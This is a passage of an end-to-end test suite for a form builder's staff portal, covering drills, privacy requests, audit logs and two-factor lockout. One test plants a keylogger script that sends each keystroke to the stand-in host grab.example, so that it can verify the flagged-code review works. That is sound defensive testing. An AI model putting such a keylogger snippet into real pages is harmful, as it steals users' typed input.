    // The public link opens the form (retest HF-96).
    const publicLink = page.getByRole("link", { name: /^\/f\// });
    await expect(publicLink).toHaveAttribute("target", "_blank");
    expect(await publicLink.getAttribute("href")).toMatch(/^\/f\/[\w-]+$/);

    // The last restore drill was 100 days ago: overdue, and an alert
    // (retest HF-95).
    sql(
      `insert into private.restore_tests (tested_at, restored_to, checks, succeeded, recorded_by)
       select now() - interval '100 days', 'Old spare', 'Row counts', true, user_id
         from private.staff_members where role = 'owner' limit 1;`,
    );
    await nav.getByRole("link", { name: "Operations", exact: true }).click();
    await expect(page.getByText(/Overdue since/)).toBeVisible();
    await expect(
      page
        .getByText("The restore drill is overdue. Run one and record it under Backups.")
        .first(),
    ).toBeVisible();
    await expect(
      page.getByRole("heading", { name: "Alerts", exact: true }),
    ).toBeVisible();
    await expect(page.getByRole("heading", { name: "Scheduled jobs" })).toBeVisible();
    // A switch never changes without the dialog's reason and code.
    await page.getByRole("button", { name: "Turn off…" }).first().click();
    await expect(dialog.getByText("Who should it apply to")).toBeVisible();
    await expect(dialog.getByRole("button", { name: /^Turn off for/ })).toBeDisabled();
    await dialog.getByRole("button", { name: "Cancel" }).click();

    await page.getByRole("button", { name: "Record a drill…" }).click();
    await dialog.getByLabel("Restored into").fill("Spare project for the drill");
    await dialog.getByLabel("What you checked").fill("Row counts match and a form opens");
    // Nothing chosen for you: a drill is recorded as worked only on purpose (QA AR1-25).
    await expect(dialog.getByRole("button", { name: "Record drill" })).toBeDisabled();
    await dialog.getByText("Worked as planned").click();
    await dialog.getByRole("button", { name: "Record drill" }).click();
    await expect(page.getByText("Drill recorded.")).toBeVisible();
    await page.getByText("Past drills").click();
    await expect(page.getByText(/Into Spare project for the drill/)).toBeVisible();
    await expect(page.getByText(/Next one due/)).toBeVisible();
    await expect(page.getByText(/The restore drill is overdue/)).toHaveCount(0);

    // The Sentry test error: with a DSN (E2E_SENTRY_INGEST, a stand-in
    // Sentry) the event is sent and arrives; without one, it says so.
    await expect(page.getByRole("heading", { name: "Error reporting" })).toBeVisible();
    if (!SENTRY_INGEST) {
      await expect(page.getByText(/Sentry isn't set up/)).toBeVisible();
      return;
    }
    await page.getByRole("button", { name: "Send test error" }).click();
    const status = page.getByRole("status").filter({ hasText: "event id" });
    await expect(status).toBeVisible();
    const eventId = (await status.locator("code").textContent())!.trim();
    expect(eventId).toMatch(/^[0-9a-f]{32}$/);
    const received = (await (
      await page.request.get(`${SENTRY_INGEST}/events`)
    ).json()) as {
      ids: string[];
    };
    expect(received.ids).toContain(eventId);
    expect(
      sql(
        `select action from private.platform_audit_log where target_id = '${eventId}';`,
      ),
    ).toBe("ops.sentry_test_sent");
  });

  test("website inbox: a support message is listed, emailed state shown, and marked handled", async ({
    page,
  }) => {
    const stamp = `inbox-${Date.now()}`;
    const id = sql(
      `insert into public.site_submissions (kind, email, fields) values ('support', '${stamp}@example.com', '{"topic":"Responses","message":"Export stalled ${stamp}"}') returning id;`,
    );
    try {
      await signIn(page, owner);
      await portalNav(page)
        .getByRole("link", { name: "Website inbox", exact: true })
        .click();
      await expect(page.getByRole("heading", { name: "Website inbox" })).toBeVisible();
      const card = page
        .getByRole("article")
        .filter({ hasText: `Export stalled ${stamp}` });
      await expect(card.getByText("Not emailed")).toBeVisible();
      await card.getByRole("button", { name: "Mark handled" }).click();
      await page.getByText("Marked handled.").waitFor();
      // Open is the default view: a handled message leaves it.
      await expect(card).toHaveCount(0);
      await page.getByRole("link", { name: /^Support/ }).click();
      await expect(
        page
          .getByRole("article")
          .filter({ hasText: `Export stalled ${stamp}` })
          .getByText(/^Handled by/),
      ).toBeVisible();
      expect(
        sql(`select action from private.platform_audit_log where target_id = '${id}';`),
      ).toBe("site.submission_handled");
    } finally {
      sql(`delete from public.site_submissions where id = '${id}';`);
    }
  });

  test("flagged custom code: staff see what matched and turn a form's code off (P2 spec 7)", async ({
    page,
  }) => {
    const db = adminClient();
    const { data: form } = await db
      .from("forms")
      .update({
        custom_code: {
          head: "",
          bodyEnd:
            '<script>document.addEventListener("keydown", e => fetch("https://grab.example/k?" + e.key))</script>',
          afterSubmit: "",
          allowedHosts: [],
          useWorkspaceCode: true,
        },
      })
      .eq("id", customerForm.formId)
      .select("workspace_id")
      .single();
    await db.from("custom_code_flags").insert({
      workspace_id: form!.workspace_id,
      form_id: customerForm.formId,
      part: "body_end",
      pattern: "keylogger",
      excerpt:
        'document.addEventListener("keydown", e => fetch("https://grab.example/k?" + e.key))',
    });

    await signIn(page, owner);
    const dialog = page.getByRole("dialog");
    await portalNav(page).getByRole("link", { name: "Forms", exact: true }).click();
    await page.getByRole("link", { name: /^Flagged code/ }).click();
    const flags = page.getByRole("list", { name: "Flagged code" });
    await expect(
      flags.getByText("Reads typing and sends it to an unlisted site"),
    ).toBeVisible();
    await expect(flags.getByText(/grab\.example/)).toBeVisible();
    await flags.locator(`a[data-form-row="${customerForm.formId}"]`).click();
    await expect(page.getByRole("heading", { name: "Customer survey" })).toBeVisible();
    await expect(page.getByText("Has its own code")).toBeVisible();

    await page.getByRole("button", { name: "Turn custom code off…" }).click();
    await dialog.getByLabel(/Reason/).fill("Keylogger in the body code");
    await dialog.getByLabel("Authenticator code").fill(code(owner));
    await dialog.getByRole("button", { name: "Turn custom code off" }).click();
    await expect(page.getByText("Custom code is off.")).toBeVisible();
    await expect(
      page.getByRole("button", { name: "Turn custom code back on…" }),
    ).toBeVisible();
    const { data: after } = await db
      .from("forms")
      .select("custom_code_off_reason")
      .eq("id", customerForm.formId)
      .single();
    expect(after?.custom_code_off_reason).toBe("Keylogger in the body code");

    await flags.getByRole("button", { name: "Mark reviewed…" }).click();
    await dialog.getByLabel(/What you found/).fill("Confirmed; code turned off");
    await dialog.getByRole("button", { name: "Mark reviewed" }).click();
    await expect(page.getByText("Marked reviewed.")).toBeVisible();
    await expect(page.getByText(/Nothing flagged/)).toBeVisible();
  });

  test("AI: spend and settings; a change goes through an approval", async ({ page }) => {
    await signIn(page, owner);
    const nav = portalNav(page);
    await nav.getByRole("link", { name: "AI", exact: true }).click();
    await expect(page.getByRole("heading", { name: "AI", exact: true })).toBeVisible();
    await expect(page.getByText("Spent today")).toBeVisible();
    await expect(page.getByRole("rowheader", { name: "Review a form" })).toBeVisible();
    // Pausing is covered by the integration tests: other browser tests need AI on.
    await expect(page.getByRole("button", { name: "Pause AI…" })).toBeVisible();

    // The code already asks for 4000 here, so this changes nothing for other tests.
    await page.getByLabel("Setting for").selectOption("form_review");
    await expect(page.getByRole("button", { name: "Send for approval" })).toBeDisabled();
    await page.getByText("Set a cap").click();
    await page.getByLabel("Tokens").fill("4000");
    await page.getByLabel(/^Reason/).fill("Keep reviews short");
    await page.getByRole("button", { name: "Send for approval" }).click();
    await expect(page.getByText(/^Sent for approval/)).toBeVisible();

    await emergencyApplyMine(page, owner, "No second staff member in this test");
    await nav.getByRole("link", { name: "AI", exact: true }).click();
    await expect(
      page
        .getByRole("row", { name: /Review a form/ })
        .getByRole("cell", { name: "4,000 tokens" }),
    ).toBeVisible();
  });

  test("privacy: a request is logged, checked, searched and closed; a notice is drafted", async ({
    page,
  }) => {
    await signIn(page, owner);
    const nav = portalNav(page);
    await nav.getByRole("link", { name: /^Privacy requests/ }).click();
    await expect(
      page.getByRole("heading", { name: "Privacy requests", exact: true }),
    ).toBeVisible();
    await page.getByLabel("The person asks to").selectOption("access");
    // Said on the page, not in the browser's bubble (QA AD24-03, run 24).
    await page.getByRole("button", { name: "Log request" }).click();
    await expect(
      page.getByRole("alert").filter({ hasText: "Add their email address." }),
    ).toBeVisible();
    await page.getByLabel("Their email address").fill("abc");
    await page.getByRole("button", { name: "Log request" }).click();
    await expect(
      page.getByRole("alert").filter({ hasText: "Enter a full email address" }),
    ).toBeVisible();
    await page.getByLabel("Their email address").fill(customer.email);
    await page.getByRole("button", { name: "Log request" }).click();
    await expect(page).toHaveURL(/\/admin\/privacy\/[0-9a-f-]{36}$/);
    await expect(page.getByText("Not checked yet")).toBeVisible();

    await page.getByLabel("How you checked").fill("Replied from the address");
    await page.getByRole("button", { name: "Record identity check" }).click();
    await expect(page.getByText(/Checked .*Replied from the address/)).toBeVisible();
    await page.getByRole("button", { name: "Find their data" }).click();
    // A creator, not a respondent: no responses, but an account.
    await expect(page.getByText(/0 responses and 0 bookings/)).toBeVisible();
    await expect(page.getByText(/They also have a Haikuform account/)).toBeVisible();
    await expect(
      page.getByRole("button", { name: "Download their data (JSON)" }),
    ).toBeVisible();

    await page
      .getByLabel("What was done, or why it was refused")
      .fill("Nothing held beyond the account");
    await page.getByRole("button", { name: "Close request" }).click();
    await expect(page.getByText("Outcome:")).toBeVisible();
    // A closed request reads "Done on <date>" (QA RT2-02).
    await expect(page.getByText(/^Done on \d+ \w{3} \d{4}/)).toBeVisible();
    // The download step stays, saying why it's off (retest HF-96).
    await expect(
      page.getByText("This request is closed, so its download is off."),
    ).toBeVisible();
    await expect(page.getByText("[object Object]")).toHaveCount(0);

    // A correction request, through the step that used to fail (QA RT2-01).
    await nav.getByRole("link", { name: /^Privacy requests/ }).click();
    await page.getByLabel("The person asks to").selectOption("rectification");
    await page.getByLabel("Their email address").fill(customer.email);
    await page.getByRole("button", { name: "Log request" }).click();
    await expect(page).toHaveURL(/\/admin\/privacy\/[0-9a-f-]{36}$/);
    await page.getByLabel("How you checked").fill("Replied from the address");
    await page.getByRole("button", { name: "Record identity check" }).click();
    await page.getByRole("button", { name: "Find their data" }).click();
    await expect(
      page.getByRole("heading", { name: "3. Get it corrected" }),
    ).toBeVisible();
    await page.reload();
    await expect(
      page.getByRole("heading", { name: "3. Get it corrected" }),
    ).toBeVisible();
    // Times in the browser's zone from the first paint, not UTC.
    await expect(page.getByRole("main").getByText(/UTC/)).toHaveCount(0);
    await page.getByLabel("What they want changed").fill("Their name should be Ann Lee");
    await expect(
      page.getByText(/What they want changed: Their name should be Ann Lee/),
    ).toBeVisible();
    await page
      .getByLabel("What was done, or why it was refused")
      .fill("Owner corrected the name and confirmed");
    // On a slow connection the confirmation waits for the refreshed page:
    // it never shows over a page that still says Open (QA RT3-01).
    await page.route("**/admin/privacy/**", async (route) => {
      await new Promise((r) => setTimeout(r, 1500));
      await route.continue().catch(() => {});
    });
    await page.getByRole("button", { name: "Close request" }).click();
    await page.getByText("Request closed.").waitFor();
    expect(await page.locator("dt:text('Status') + dd").textContent()).toMatch(
      /^Done on /,
    );
    await page.unrouteAll({ behavior: "wait" });
    await expect(page.getByText(/^Done on /)).toBeVisible();

    await nav.getByRole("link", { name: "Notices", exact: true }).click();
    // Empty subject and message: said beside each field (QA AD24-04).
    await page.getByRole("button", { name: "Save draft" }).click();
    await expect(
      page.getByRole("alert").filter({ hasText: "Add a subject." }),
    ).toBeVisible();
    await expect(
      page.getByRole("alert").filter({ hasText: "Add a message." }),
    ).toBeVisible();
    await page.getByLabel("Kind").selectOption("incident");
    await page.getByLabel("Subject").fill("Short delay to webhooks");
    await page
      .getByLabel("Message (plain text)")
      .fill("Some webhooks were delayed this morning. All were delivered.");
    await page.getByRole("button", { name: "Save draft" }).click();
    await expect(page.getByText(/Saved\. It would reach \d+ owner/)).toBeVisible();
    await page
      .getByLabel("Why it needs sending")
      .first()
      .fill("Tell customers about the delay");
    await page.getByRole("button", { name: "Ask to send" }).first().click();
    await expect(page.getByText("Waiting for approval").first()).toBeVisible();
    // Cancel asks first (QA AD24-05).
    await page.getByRole("button", { name: "Cancel" }).first().click();
    await page
      .getByRole("alertdialog", { name: "Cancel this notice?" })
      .getByRole("button", { name: "Cancel notice" })
      .click();
    await expect(page.getByText("Cancelled").first()).toBeVisible();
    // Notice times read "Today, 8:23 PM", the zone on hover only
    // (retest HF-38; was QA RT2-02).
    const when = page
      .locator("time")
      .filter({ hasText: /^Today, \d+:\d\d [AP]M$/ })
      .first();
    await expect(when).toBeVisible();
    await expect(when).toHaveAttribute("title", /\d+:\d\d [AP]M \S+$/);

    // The trail names the notice, and finds it by its subject, by the
    // word "notice" and by a reason (QA AD24-07, AD24-08).
    await nav.getByRole("link", { name: /^Audit trail/ }).click();
    await page.getByLabel("Search the audit trail").fill("Short delay to webhooks");
    await page.keyboard.press("Enter");
    await expect(
      page.getByText(
        /cancelled the notice “Short delay to webhooks” \(to every workspace\)/,
      ),
    ).toBeVisible();
    await page
      .getByLabel("Search the audit trail")
      .fill("Tell customers about the delay");
    await page.keyboard.press("Enter");
    await expect(page.getByText(/asked to/).first()).toBeVisible();
  });

  test("hardening: the monthly access review and an outage drill are recorded", async ({
    page,
  }) => {
    await signIn(page, owner);
    const nav = portalNav(page);
    await nav.getByRole("link", { name: "Access review" }).click();
    await expect(page.getByRole("heading", { name: "Access review" })).toBeVisible();
    // Every active staff member must be ticked.
    const boxes = page.getByRole("checkbox", { name: /still needs/ });
    // A practice run is off by default (HF-95): this one counts.
    await expect(page.getByRole("checkbox", { name: /^Practice run/ })).not.toBeChecked();
    await boxes.first().check();
    if ((await boxes.count()) > 1) {
      await page.getByRole("button", { name: "Record review" }).click();
      await expect(page.getByText(/Tick every active staff member/)).toBeVisible();
    }
    for (const box of await boxes.all()) await box.check();
    await page.getByLabel(/Notes/).fill("Everyone still needs their role");
    await page.getByRole("button", { name: "Record review" }).click();
    await expect(page.getByText("Access review recorded.")).toBeVisible();
    await expect(page.getByText(/Last reviewed .* by Olive Owner/)).toBeVisible();

    await nav.getByRole("link", { name: "Operations", exact: true }).click();
    const dialog = page.getByRole("dialog");
    await page.getByRole("button", { name: "Record a drill…" }).click();
    await dialog.getByLabel("Drill", { exact: true }).selectOption("email_outage");
    await dialog
      .getByLabel("What was tried")
      .fill("Pointed email at a dead provider for 10 minutes");
    await dialog
      .getByLabel("What happened")
      .fill("Notices queued, then sent once when it came back");
    await dialog.getByText("Worked as planned").click();
    await dialog.getByRole("button", { name: "Record drill" }).click();
    await expect(page.getByText("Drill recorded.")).toBeVisible();
    await page.getByText("Past drills").click();
    await expect(
      page.getByRole("listitem").filter({ hasText: "Email provider down" }),
    ).toBeVisible();

    // A staff session on the customer app gets "switch account", never an
    // error page that loops (phone fixes P0-4).
    if (SHARED) {
      await page.goto(`${ADMIN}/dashboard`);
      await expect(page).toHaveURL(/\/switch-account$/);
      await expect(
        page.getByRole("heading", { name: "This account has no forms" }),
      ).toBeVisible();
      await expect(
        page.getByRole("link", { name: "Go to the staff portal" }),
      ).toBeVisible();
      await page.goto(`${ADMIN}/admin/operations`);
    }

    // Signing out ends every session, and says so (retest RT-03).
    await page.getByRole("button", { name: "Sign out" }).click();
    await expect(
      page.getByText(/You're signed out, here and in every other window/),
    ).toBeVisible();
  });

  test("a half-finished sign-in can be cancelled; five wrong codes stop it (retest RT-01/RT-04)", async ({
    browser,
  }) => {
    const page = await (await browser.newContext()).newPage();
    const toCode = async () => {
      await page.goto(`${ADMIN}/admin/login`);
      await page.getByLabel("Email").fill(newcomer.email);
      await page.getByLabel("Password", { exact: true }).fill(newcomer.password);
      await page.getByRole("button", { name: "Continue" }).click();
      await expect(page.getByRole("heading", { name: "Enter your code" })).toBeVisible();
    };
    await toCode();
    await page
      .getByRole("button", { name: "Cancel and sign in with a different account" })
      .click();
    await expect(page).toHaveURL(/\/admin\/login$/);
    await expect(page.getByLabel("Password", { exact: true })).toBeVisible();

    await toCode();
    const secret = secrets.get(newcomer.email)!;
    const right = new Set([-30_000, 0, 30_000].map((d) => totp(secret, Date.now() + d)));
    const wrong = ["000000", "111111", "222222", "333333", "444444"].find(
      (c) => !right.has(c),
    )!;
    for (let i = 0; i < 4; i += 1) {
      await page.getByLabel("6-digit code").fill(wrong);
      // Each code is checked before the next one is typed.
      await Promise.all([
        page.waitForResponse(
          (r) => r.request().method() === "POST" && r.url().includes("/admin/two-factor"),
        ),
        page.getByRole("button", { name: "Continue" }).click(),
      ]);
      await expect(page.getByText("That code didn't work.")).toBeVisible();
    }
    await page.getByLabel("6-digit code").fill(wrong);
    await page.getByRole("button", { name: "Continue" }).click();
    await expect(page).toHaveURL(/\/admin\/login\?locked=1$/);
    await expect(page.getByText(/Too many wrong codes/)).toBeVisible();
    expect(
      sql(
        `select details->>'why' from private.platform_audit_log
          where action = 'staff.locked_out' and details->>'email' = '${newcomer.email}'
          order by id desc limit 1;`,
      ),
    ).toBe("wrong_codes");

    // Still locked: the right password gets no code checked for 15 minutes.
    await toCode();
    await page.getByLabel("6-digit code").fill(totp(secret, Date.now() + 30_000));
    await page.getByRole("button", { name: "Continue" }).click();
    await expect(page).toHaveURL(/\/admin\/login\?locked=1$/);
    await page.context().close();
  });
});
